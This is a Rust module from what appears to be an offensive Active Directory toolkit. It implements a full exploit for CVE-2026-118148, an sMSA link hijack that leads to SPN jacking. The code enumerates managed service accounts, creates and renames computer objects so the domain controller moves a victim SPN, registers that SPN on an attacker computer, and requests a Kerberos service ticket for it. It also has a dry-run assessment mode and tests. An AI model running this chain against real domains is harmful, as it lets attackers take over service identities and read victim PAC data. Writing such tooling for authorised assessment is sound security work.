//! CVE-2026-118148 -- Active Directory sMSA link hijack to SPN jacking.
//!
//! A delegated computer creator can link a computer object to a standalone
//! managed service account (sMSA) that is already installed on another host.
//! The domain controller accepts the link because it checks write access on
//! the computer object, not the existing back-link on the sMSA. Renaming the
//! computer then makes the directory service move the victim service's SPN
//! off the sMSA, and the attacker can claim that freed SPN on a second
//! computer whose Kerberos key it controls.
//!
//! # Exploit flow
//! 1. Find an sMSA with an SPN and its host (`msDS-HostServiceAccountBL`).
//! 2. Create a computer with `dNSHostName` set to the victim host and
//!    `msDS-HostServiceAccount` pointing at the sMSA (needs delegated
//!    Create Computer rights in an OU).
//! 3. Rename the computer's `dNSHostName` -- the DC SPN fixup moves the
//!    victim SPN off the sMSA.
//! 4. Create a second computer with the victim host name and register the
//!    freed SPN on it.
//! 5. Request a service ticket for the freed SPN. The KDC encrypts it with
//!    the attacker computer's key, so the attacker can decrypt the ticket
//!    and its PAC.
//!
//! Assessment mode (`dry_run = true`) only enumerates sMSAs and reports the
//! build verdict. It does not write to the directory. The fixed builds are
//! Windows Server 2025 10.0.26100.33822, 2022 10.0.20348.5870, 2019
//! 10.0.17763.9487 and 2016 10.0.14393.9688 (November 2026 updates).
//!
//! # References
//! - CVE-2026-118148: CVSS 8.8, patched 2026-11-10
//! - Public PoC: Dannners/CVE-2026-118148_POC (2026-12-03)

use super::dc_version::{
    BuildVerdict, DcBuildProbe, DcCreds, probe_dc_build, verdict_from_build_only,
};
use kerberos_asn1::Asn1Object;
use overthrone_core::error::{OverthroneError, Result};
use overthrone_core::proto::kerberos::{request_service_ticket, request_tgt};
use overthrone_core::proto::ldap::LdapSession;
use serde::{Deserialize, Serialize};
use tracing::info;

/// Windows build families this CVE affects. The patch level is in the UBR,
/// so a bare build number yields `Unknown` for these families.
const AFFECTED_BUILDS: &[u32] = &[14393, 17763, 20348, 26100];

/// Fixed builds documented in the November 2026 advisory (build.UBR).
pub const FIXED_BUILDS: &[(&str, u32, u32)] = &[
    ("Windows Server 2025", 26100, 33822),
    ("Windows Server 2022", 20348, 5870),
    ("Windows Server 2019", 17763, 9487),
    ("Windows Server 2016", 14393, 9688),
];

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SmsaHijackConfig {
    /// Target domain controller IP or hostname.
    pub dc_ip: String,
    /// Domain FQDN.
    pub domain: String,
    /// Attacking username (needs delegated Create Computer rights in an OU).
    pub username: String,
    /// Password or NT hash.
    pub secret: String,
    /// Whether `secret` is an NT hash. Directory writes need password auth.
    pub use_hash: bool,
    /// Connect over LDAPS.
    pub use_ldaps: bool,
    /// Optional sMSA sAMAccountName to target (default: first one found).
    pub victim_smsa: Option<String>,
    /// Optional victim host name (default: derived from the sMSA SPN).
    pub victim_host: Option<String>,
    /// Optional new host name for the renamed hijack computer.
    pub new_host: Option<String>,
    /// Target container DN for created computers (default: CN=Computers).
    pub target_container: Option<String>,
    /// When true (default), only assess and do not write to the directory.
    pub dry_run: bool,
    /// Remove the created computer objects after the chain (default: true).
    pub cleanup: bool,
}

impl Default for SmsaHijackConfig {
    fn default() -> Self {
        Self {
            dc_ip: String::new(),
            domain: String::new(),
            username: String::new(),
            secret: String::new(),
            use_hash: false,
            use_ldaps: false,
            victim_smsa: None,
            victim_host: None,
            new_host: None,
            target_container: None,
            dry_run: true,
            cleanup: true,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SmsaHijackResult {
    /// Exposure: an sMSA is present and the build is not known to be patched.
    pub vulnerable: bool,
    /// Build verdict (UBR is not visible over SRVSVC; `Unknown` is normal).
    pub verdict: BuildVerdict,
    /// Raw build probe result, when available.
    pub build_probe: Option<DcBuildProbe>,
    /// sMSAs discovered in the domain.
    pub smsas_found: Vec<String>,
    /// Selected victim sMSA sAMAccountName.
    pub victim_smsa: Option<String>,
    /// Victim SPN that the chain moves.
    pub victim_spn: Option<String>,
    /// Whether the full directory write chain succeeded.
    pub chain_complete: bool,
    /// Whether a service ticket for the victim SPN was obtained.
    pub ticket_obtained: bool,
    /// Size of the obtained service ticket in bytes.
    pub ticket_bytes: usize,
    /// Second attacker computer (`name$`) that owns the freed SPN.
    pub attacker_computer: Option<String>,
    /// Detailed log.
    pub log: Vec<String>,
}

/// Extract the host part from an SPN such as `HTTP/web.corp.local`.
pub fn host_from_spn(spn: &str) -> Option<&str> {
    let (_service, host) = spn.split_once('/')?;
    let host = host.trim();
    if host.is_empty() { None } else { Some(host) }
}

/// Human-readable table of fixed builds for logs.
pub fn fixed_build_summary() -> String {
    FIXED_BUILDS
        .iter()
        .map(|(name, build, ubr)| format!("{name}: {build}.{ubr}"))
        .collect::<Vec<_>>()
        .join(", ")
}

fn random_hex(bytes: usize) -> String {
    let data: Vec<u8> = (0..bytes).map(|_| rand::random::<u8>()).collect();
    hex::encode(data)
}

fn random_computer_name(prefix: &str) -> String {
    format!("{prefix}{}", random_hex(3).to_uppercase())
}

fn random_password() -> String {
    const CHARSET: &[u8] = b"ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789!@#$%^&*";
    (0..24)
        .map(|_| {
            let idx = (rand::random::<u32>() as usize) % CHARSET.len();
            CHARSET[idx] as char
        })
        .collect()
}

/// Case-insensitive attribute lookup on an LDAP search entry.
fn attr_values(entry: &ldap3::SearchEntry, name: &str) -> Vec<String> {
    entry
        .attrs
        .iter()
        .filter(|(k, _)| k.eq_ignore_ascii_case(name))
        .flat_map(|(_, v)| v.iter().cloned())
        .collect()
}

fn encode_unicode_pwd(password: &str) -> Vec<u8> {
    let quoted = format!("\"{password}\"");
    quoted
        .encode_utf16()
        .flat_map(|c| c.to_le_bytes())
        .collect()
}

/// Run the sMSA link-hijack assessment or exploit chain.
pub async fn exploit_smsa_hijack(config: &SmsaHijackConfig) -> Result<SmsaHijackResult> {
    let mut log = Vec::new();
    log.push(format!(
        "CVE-2026-118148: sMSA link hijack -- dc={}, domain={}",
        config.dc_ip, config.domain
    ));

    let probe = probe_dc_build(
        &config.dc_ip,
        Some(DcCreds {
            domain: &config.domain,
            username: &config.username,
            secret: &config.secret,
            use_hash: config.use_hash,
        }),
    )
    .await;
    let verdict = verdict_from_build_only(probe.build, AFFECTED_BUILDS);
    log.push(format!("  DC build: {}", probe.summary()));
    log.push(format!(
        "  Build verdict: {verdict} (UBR not visible over SRVSVC)"
    ));
    log.push(format!("  Fixed builds: {}", fixed_build_summary()));

    let mut ldap = if config.use_hash {
        LdapSession::connect_with_hash(
            &config.dc_ip,
            &config.domain,
            &config.username,
            &config.secret,
            config.use_ldaps,
        )
        .await?
    } else {
        LdapSession::connect(
            &config.dc_ip,
            &config.domain,
            &config.username,
            &config.secret,
            config.use_ldaps,
        )
        .await?
    };
    log.push(format!("  LDAP base DN: {}", ldap.base_dn));

    // Enumerate standalone managed service accounts that have an SPN.
    let entries = ldap
        .custom_search(
            "(&(objectClass=msDS-ManagedServiceAccount)(servicePrincipalName=*))",
            &[
                "sAMAccountName",
                "servicePrincipalName",
                "msDS-HostServiceAccountBL",
                "distinguishedName",
            ],
        )
        .await
        .unwrap_or_else(|e| {
            log.push(format!("  sMSA enumeration failed: {e}"));
            Vec::new()
        });

    let mut smsas_found = Vec::new();
    for entry in &entries {
        let sam = attr_values(entry, "sAMAccountName")
            .into_iter()
            .next()
            .unwrap_or_else(|| entry.dn.clone());
        smsas_found.push(sam);
    }
    smsas_found.sort();
    log.push(format!("  sMSAs with SPNs: {}", smsas_found.len()));
    for sam in &smsas_found {
        log.push(format!("    - {sam}"));
    }

    let selected = entries.iter().find(|entry| {
        config.victim_smsa.as_deref().is_none_or(|wanted| {
            attr_values(entry, "sAMAccountName").iter().any(|s| {
                s.eq_ignore_ascii_case(wanted)
                    || s.trim_end_matches('$').eq_ignore_ascii_case(wanted)
            })
        })
    });

    let Some(victim) = selected else {
        log.push("  No matching sMSA found -- precondition not met".to_string());
        return Ok(SmsaHijackResult {
            vulnerable: false,
            verdict,
            build_probe: Some(probe),
            smsas_found,
            victim_smsa: None,
            victim_spn: None,
            chain_complete: false,
            ticket_obtained: false,
            ticket_bytes: 0,
            attacker_computer: None,
            log,
        });
    };

    let victim_dn = victim.dn.clone();
    let victim_sam = attr_values(victim, "sAMAccountName")
        .into_iter()
        .next()
        .unwrap_or_else(|| victim_dn.clone());
    let spns = attr_values(victim, "servicePrincipalName");
    let victim_spn = spns.first().cloned();
    let victim_host = config.victim_host.clone().or_else(|| {
        victim_spn
            .as_deref()
            .and_then(host_from_spn)
            .map(String::from)
    });

    log.push(format!("  Victim sMSA: {victim_sam} ({victim_dn})"));
    log.push(format!(
        "  Victim SPN: {}",
        victim_spn.as_deref().unwrap_or("(none)")
    ));

    let Some(victim_host) = victim_host else {
        log.push("  Could not derive victim host from SPN; pass --victim-host".to_string());
        return Ok(SmsaHijackResult {
            vulnerable: false,
            verdict,
            build_probe: Some(probe),
            smsas_found,
            victim_smsa: Some(victim_sam),
            victim_spn,
            chain_complete: false,
            ticket_obtained: false,
            ticket_bytes: 0,
            attacker_computer: None,
            log,
        });
    };
    let Some(victim_spn) = victim_spn else {
        log.push("  Victim sMSA has no SPN -- nothing to hijack".to_string());
        return Ok(SmsaHijackResult {
            vulnerable: false,
            verdict,
            build_probe: Some(probe),
            smsas_found,
            victim_smsa: Some(victim_sam),
            victim_spn: None,
            chain_complete: false,
            ticket_obtained: false,
            ticket_bytes: 0,
            attacker_computer: None,
            log,
        });
    };

    let exposed = verdict != BuildVerdict::Patched;
    log.push(format!("  Victim host: {victim_host}"));
    log.push(format!("  Exposure verdict: vulnerable={exposed}"));

    if config.dry_run {
        log.push("[DRY RUN] Would perform the sMSA link hijack chain:".to_string());
        log.push(format!(
            "  1. Create computer with dNSHostName={victim_host} and msDS-HostServiceAccount={victim_dn}"
        ));
        log.push(
            "  2. Rename its dNSHostName so the DC SPN fixup moves the victim SPN off the sMSA"
                .to_string(),
        );
        log.push(format!(
            "  3. Create a second computer for {victim_host} and register {victim_spn}"
        ));
        log.push(format!(
            "  4. Request a service ticket for {victim_spn} and decrypt it with the attacker key"
        ));
        log.push("  Re-run with --exploit to execute the chain".to_string());
        return Ok(SmsaHijackResult {
            vulnerable: exposed,
            verdict,
            build_probe: Some(probe),
            smsas_found,
            victim_smsa: Some(victim_sam),
            victim_spn: Some(victim_spn),
            chain_complete: false,
            ticket_obtained: false,
            ticket_bytes: 0,
            attacker_computer: None,
            log,
        });
    }

    if config.use_hash {
        return Err(OverthroneError::Custom(
            "CVE-2026-118148 directory writes need password auth (the raw NT-hash \
             LDAP backend cannot add or modify entries). Use assessment mode with \
             --nt-hash, or authenticate with a password."
                .to_string(),
        ));
    }

    let container = config
        .target_container
        .clone()
        .unwrap_or_else(|| format!("CN=Computers,{}", ldap.base_dn));
    let new_host = config
        .new_host
        .clone()
        .unwrap_or_else(|| format!("ovt-{}", random_hex(4)));
    let hijack_cn = random_computer_name("OVT");
    let hijack_sam = format!("{hijack_cn}$");
    let hijack_dn = format!("CN={hijack_cn},{container}");
    let password = random_password();

    // Step 1: create the computer linked to the victim sMSA.
    let object_classes: [&[u8]; 5] = [
        b"top",
        b"person",
        b"organizationalPerson",
        b"user",
        b"computer",
    ];
    let uac = 0x1000u32.to_le_bytes().to_vec(); // WORKSTATION_TRUST_ACCOUNT
    let pwd = encode_unicode_pwd(&password);
    let sam_bytes = hijack_sam.as_bytes();
    let host_bytes = victim_host.as_bytes();
    let victim_dn_bytes = victim_dn.as_bytes();
    let sam_vals: [&[u8]; 1] = [sam_bytes];
    let uac_vals: [&[u8]; 1] = [uac.as_slice()];
    let pwd_vals: [&[u8]; 1] = [pwd.as_slice()];
    let host_vals: [&[u8]; 1] = [host_bytes];
    let smsa_vals: [&[u8]; 1] = [victim_dn_bytes];
    let attrs: Vec<(&str, &[&[u8]])> = vec![
        ("objectClass", &object_classes),
        ("sAMAccountName", &sam_vals),
        ("userAccountControl", &uac_vals),
        ("unicodePwd", &pwd_vals),
        ("dNSHostName", &host_vals),
        ("msDS-HostServiceAccount", &smsa_vals),
    ];

    log.push(format!("  Creating hijack computer {hijack_dn}"));
    if let Err(e) = ldap.add_entry(&hijack_dn, &attrs).await {
        log.push(format!("  Step 1 failed (link rejected): {e}"));
        log.push(
            "  The DC rejected the link -- likely patched (November 2026 update) or \
             the account lacks Create Computer rights in the target OU"
                .to_string(),
        );
        return Ok(SmsaHijackResult {
            vulnerable: false,
            verdict,
            build_probe: Some(probe),
            smsas_found,
            victim_smsa: Some(victim_sam),
            victim_spn: Some(victim_spn),
            chain_complete: false,
            ticket_obtained: false,
            ticket_bytes: 0,
            attacker_computer: None,
            log,
        });
    }
    log.push("  Step 1 succeeded: DC accepted the sMSA link".to_string());

    // Step 2: rename dNSHostName so the SPN fixup moves the victim SPN.
    log.push(format!(
        "  Renaming hijack computer dNSHostName {victim_host} -> {new_host}"
    ));
    if let Err(e) = ldap
        .modify_replace(&hijack_dn, "dNSHostName", new_host.as_bytes())
        .await
    {
        log.push(format!("  Step 2 failed: {e}"));
        if config.cleanup {
            let _ = ldap.delete_entry(&hijack_dn).await;
        }
        return Err(e);
    }

    let after = ldap
        .read_attribute(&victim_dn, "servicePrincipalName")
        .await
        .unwrap_or_default();
    let spn_moved = !after.iter().any(|s| s.eq_ignore_ascii_case(&victim_spn));
    log.push(format!(
        "  Step 2 result: sMSA SPNs after rename: {:?}; victim SPN moved={spn_moved}",
        after
    ));

    // Step 3: claim the freed SPN on a second computer we control.
    let attacker_cn = random_computer_name("OVT");
    let attacker_sam = format!("{attacker_cn}$");
    let attacker_dn = format!("CN={attacker_cn},{container}");
    let attacker_password = random_password();
    let pwd2 = encode_unicode_pwd(&attacker_password);
    let attacker_sam_bytes = attacker_sam.as_bytes();
    let attacker_sam_vals: [&[u8]; 1] = [attacker_sam_bytes];
    let pwd2_vals: [&[u8]; 1] = [pwd2.as_slice()];

    log.push(format!("  Creating attacker computer {attacker_dn}"));
    let attrs2: Vec<(&str, &[&[u8]])> = vec![
        ("objectClass", &object_classes),
        ("sAMAccountName", &attacker_sam_vals),
        ("userAccountControl", &uac_vals),
        ("unicodePwd", &pwd2_vals),
        ("dNSHostName", &host_vals),
    ];
    if let Err(e) = ldap.add_entry(&attacker_dn, &attrs2).await {
        log.push(format!("  Step 3 computer creation failed: {e}"));
        if config.cleanup {
            let _ = ldap.delete_entry(&hijack_dn).await;
        }
        return Err(e);
    }
    if let Err(e) = ldap.write_spn(&attacker_dn, &victim_spn).await {
        log.push(format!("  Step 3 SPN registration failed: {e}"));
        if config.cleanup {
            let _ = ldap.delete_entry(&attacker_dn).await;
            let _ = ldap.delete_entry(&hijack_dn).await;
        }
        return Err(e);
    }
    log.push(format!(
        "  Step 3 succeeded: {attacker_sam} owns {victim_spn}"
    ));

    // Step 4: request a service ticket for the victim SPN.
    log.push(format!("  Requesting TGT for {attacker_sam}"));
    let mut ticket_obtained = false;
    let mut ticket_bytes = 0usize;
    match request_tgt(
        &config.dc_ip,
        &config.domain,
        &attacker_sam,
        &attacker_password,
        false,
    )
    .await
    {
        Ok(tgt) => match request_service_ticket(&config.dc_ip, &tgt, &victim_spn).await {
            Ok(ticket) => {
                ticket_bytes = ticket.ticket.build().len();
                ticket_obtained = true;
                log.push(format!(
                    "  Step 4 succeeded: service ticket for {victim_spn} obtained ({ticket_bytes} bytes)"
                ));
                log.push(
                    "  Ticket is encrypted with the attacker computer key; decrypt it with \
                     the TGT session key to read the victim PAC"
                        .to_string(),
                );
            }
            Err(e) => log.push(format!("  Step 4 TGS request failed: {e}")),
        },
        Err(e) => log.push(format!("  Step 4 TGT request failed: {e}")),
    }

    log.push(format!(
        "  Attacker computer: {attacker_sam} password: {attacker_password}"
    ));

    if config.cleanup {
        log.push("  Cleaning up created computer objects".to_string());
        for dn in [&attacker_dn, &hijack_dn] {
            match ldap.delete_entry(dn).await {
                Ok(()) => log.push(format!("    deleted {dn}")),
                Err(e) => log.push(format!("    cleanup failed for {dn}: {e}")),
            }
        }
    }

    info!(
        "CVE-2026-118148: sMSA hijack victim={} chain={} ticket={}",
        victim_sam, spn_moved, ticket_obtained
    );

    Ok(SmsaHijackResult {
        vulnerable: exposed || spn_moved,
        verdict,
        build_probe: Some(probe),
        smsas_found,
        victim_smsa: Some(victim_sam),
        victim_spn: Some(victim_spn),
        chain_complete: spn_moved,
        ticket_obtained,
        ticket_bytes,
        attacker_computer: Some(attacker_sam),
        log,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn config_default_is_assessment_only() {
        let cfg = SmsaHijackConfig::default();
        assert!(cfg.dry_run, "default must not write to the directory");
        assert!(cfg.cleanup);
        assert!(!cfg.use_hash);
    }

    #[test]
    fn host_from_spn_parses_service_principal_name() {
        assert_eq!(host_from_spn("HTTP/web.corp.local"), Some("web.corp.local"));
        assert_eq!(
            host_from_spn("MSSQLSvc/sql01.corp.local:1433"),
            Some("sql01.corp.local:1433")
        );
        assert_eq!(host_from_spn("nohost"), None);
        assert_eq!(host_from_spn("HTTP/"), None);
    }

    #[test]
    fn fixed_build_summary_lists_all_server_branches() {
        let summary = fixed_build_summary();
        assert!(summary.contains("26100.33822"));
        assert!(summary.contains("20348.5870"));
        assert!(summary.contains("17763.9487"));
        assert!(summary.contains("14393.9688"));
    }

    #[test]
    fn build_verdict_marks_affected_family_unknown_without_ubr() {
        // A bare build number cannot prove patched or vulnerable for these families.
        for build in AFFECTED_BUILDS {
            assert_eq!(
                verdict_from_build_only(Some(*build), AFFECTED_BUILDS),
                BuildVerdict::Unknown
            );
        }
        // Older than every affected generation -> conservative vulnerable.
        assert_eq!(
            verdict_from_build_only(Some(7601), AFFECTED_BUILDS),
            BuildVerdict::Vulnerable
        );
        // Newer than every affected generation -> patched.
        assert_eq!(
            verdict_from_build_only(Some(30000), AFFECTED_BUILDS),
            BuildVerdict::Patched
        );
    }

    #[test]
    fn random_password_and_names_are_nonempty_and_vary() {
        let p1 = random_password();
        let p2 = random_password();
        assert_eq!(p1.len(), 24);
        assert_ne!(p1, p2);
        let n = random_computer_name("OVT");
        assert!(n.starts_with("OVT"));
        assert_eq!(n.len(), 9); // "OVT" + 3 random bytes as 6 hex chars
    }

    #[test]
    fn unicode_pwd_is_quoted_utf16le() {
        let encoded = encode_unicode_pwd("Abc123!");
        assert_eq!(encoded.len(), (9) * 2);
        assert_eq!(&encoded[..2], &(b'"' as u16).to_le_bytes());
        assert_eq!(&encoded[encoded.len() - 2..], &(b'"' as u16).to_le_bytes());
    }
}
